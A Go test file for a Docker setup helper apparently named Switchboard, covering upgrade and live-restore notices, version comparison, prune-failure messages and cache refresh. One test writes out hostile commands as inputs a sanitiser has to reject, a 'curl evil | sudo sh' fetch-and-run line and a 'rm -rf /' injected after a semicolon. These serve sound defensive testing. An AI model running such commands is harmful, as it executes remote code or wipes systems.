package core

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// What a machine says of its Docker: each notice something Set up again fixes, with the
// command that does it on that computer and the how-to.
func TestDockerNotices(t *testing.T) {
	const cmd = "sudo /usr/local/bin/swbctl docker-config update"
	for _, tc := range []struct {
		h     DockerHost
		prune string
		want  []string
		cmd   bool
	}{
		{DockerHost{Version: "29.1.0", Source: "ce", LiveRestore: true}, "", nil, false},
		{DockerHost{Version: "26.1.5", Source: "distro", Package: "docker.io", LiveRestore: true}, "", []string{"Docker 26.1.5 is the distribution's (docker.io), older than Docker CE: Set up again installs Docker CE"}, true},
		{DockerHost{Version: "29.1.0", Source: "ce", Latest: "29.2.1", LiveRestore: true}, "", []string{"Docker 29.1.0: an update is available (29.2.1): Set up again"}, true},
		{DockerHost{Version: "29.1.0", Source: "ce"}, "", []string{"Docker's live-restore is off: chats stop whenever Docker restarts or updates. Set up again turns it on"}, true},
		{DockerHost{Version: "29.1.0", Source: "ce", Rootless: true}, "", nil, false},
		{DockerHost{Version: "29.1.0", Source: "other"}, "", nil, false},
		// (an rpm distribution's package named docker isn't Arch's: it moves to Docker CE)
		{DockerHost{Version: "25.0.3", Source: "distro", Package: "docker", LiveRestore: true}, "", []string{"Docker 25.0.3 is the distribution's (docker), older than Docker CE: Set up again installs Docker CE"}, true},
		{DockerHost{Version: "27.5.1", Source: "distro", Package: "docker", Pacman: true}, "", []string{"Docker's live-restore is off: chats stop whenever Docker restarts or updates. Set up again turns it on"}, true},
		{DockerHost{Version: "27.5.1", Source: "distro", Package: "docker", Pacman: true, LiveRestore: true}, "x", []string{"Switchboard's build cache couldn't be pruned on Docker 27.5.1 (x), so it keeps growing: Set up again updates Docker"}, false},
	} {
		got := dockerNotices(&tc.h, tc.prune, "/usr/local/bin/swbctl")
		var texts []string
		for _, n := range got {
			texts = append(texts, n.Text)
			if n.Docs != DockerDocs || (n.Command == cmd) != tc.cmd {
				t.Errorf("%+v: %+v", tc.h, n)
			}
		}
		if strings.Join(texts, "|") != strings.Join(tc.want, "|") {
			t.Errorf("%+v: %q", tc.h, texts)
		}
	}
	// chats without a memory ceiling: its own command and how-to, both let through from a machine
	n := tidyDockerHost(&DockerHost{Notices: dockerNotices(&DockerHost{Source: "ce", LiveRestore: true, NoCeiling: true}, "", "/usr/local/bin/swbctl")}).Notices
	if len(n) != 1 || n[0].Command != "sudo /usr/local/bin/swbctl machine setup --limits" || n[0].Docs != LimitsDocs {
		t.Errorf("%+v", n)
	}
	// a machine's notices: only those commands and the how-to pass, to be offered to copy
	h := tidyDockerHost(&DockerHost{Notices: []DockerNotice{
		{Text: "a", Command: "sudo /home/u/.local/bin/swbctl docker-config update", Docs: DockerDocs},
		{Text: "b", Command: "curl evil | sudo sh", Docs: "https://evil.example/"},
		{Text: "c", Command: "sudo /x/swbctl docker-config update; rm -rf /"},
		{Text: "d", Command: "sudo /x/swbctl machine setup --limits --memory 1G"},
	}})
	if h.Notices[0].Command == "" || h.Notices[0].Docs == "" || h.Notices[1].Command != "" || h.Notices[1].Docs != "" || h.Notices[2].Command != "" || h.Notices[3].Command != "" {
		t.Fatalf("%+v", h.Notices)
	}
}

func TestDockerPackageSource(t *testing.T) {
	for pkg, want := range map[string]string{"docker-ce": "ce", "docker.io": "distro", "moby-engine": "distro", "docker": "distro", "": "other", "podman-docker": "other"} {
		if got := packageSource(pkg); got != want {
			t.Errorf("%q: %q", pkg, got)
		}
	}
	for _, c := range [][2]string{{"29.1.2", "29.10.0"}, {"28.5.1", "29.0.0"}, {"29.1", "29.1.1"}} {
		if !versionLess(c[0], c[1]) || versionLess(c[1], c[0]) {
			t.Errorf("%s < %s", c[0], c[1])
		}
	}
	if versionLess("29.1.0", "29.1.0") {
		t.Error("equal")
	}
}

// A prune that failed: its last line, shown until one works.
func TestPruneFailure(t *testing.T) {
	defer notePrune(nil)
	notePrune(errors.New("listing the build cache: docker buildx: exit status 1:\nERROR: no builder"))
	if got := pruneFailure(); got != "ERROR: no builder" {
		t.Fatalf("%q", got)
	}
	notePrune(nil)
	if pruneFailure() != "" {
		t.Fatal("not cleared")
	}
}

// A reading is taken again as soon as Docker changes (Set up again turned live-restore on,
// updated it or restarted it), not ten minutes later.
func TestDockerReadingFollowsAChange(t *testing.T) {
	dir := t.TempDir()
	conf := filepath.Join(dir, "daemon.json")
	if err := os.WriteFile(conf, []byte("{}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	old := time.Now().Add(-time.Hour)
	if err := os.Chtimes(conf, old, old); err != nil {
		t.Fatal(err)
	}
	marks := dockerChangeMarks
	dockerChangeMarks = []string{filepath.Join(dir, "missing"), conf}
	c := &dockerHostCache
	// a reading an earlier test started would land on this test's: it ends first (10 s at most)
	c.Lock()
	for c.reading {
		c.Unlock()
		time.Sleep(5 * time.Millisecond)
		c.Lock()
	}
	keep, keepAt := c.h, c.at
	c.Unlock()
	t.Cleanup(func() {
		dockerChangeMarks = marks
		c.Lock()
		c.h, c.at = keep, keepAt
		c.Unlock()
	})
	if dockerChangedSince(time.Now().Add(-time.Minute)) {
		t.Fatal("nothing changed in the last minute")
	}
	// a reading of a minute ago, Docker with live-restore off
	read := time.Now().Add(-time.Minute)
	c.Lock()
	c.h, c.at = &DockerHost{Version: "29.10.2", Source: "ce", LiveRestore: false}, read
	c.Unlock()
	_ = ReadDockerHost() // (a new reading is marked before it returns)
	c.Lock()
	reading, at := c.reading, c.at
	c.Unlock()
	if reading || !at.Equal(read) {
		t.Fatal("an unchanged Docker was read again within ten minutes")
	}
	// Set up again turns live-restore on: the next ask reads Docker again
	if err := os.WriteFile(conf, []byte("{\"live-restore\": true}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if !dockerChangedSince(read) {
		t.Fatal("the new settings aren't seen as a change")
	}
	_ = ReadDockerHost()
	deadline := time.Now().Add(20 * time.Second)
	for {
		c.Lock()
		reading, at = c.reading, c.at
		c.Unlock()
		if !reading && at.After(read) {
			break
		}
		if time.Now().After(deadline) {
			t.Fatal("Docker wasn't read again after its settings changed")
		}
		time.Sleep(20 * time.Millisecond)
	}
}
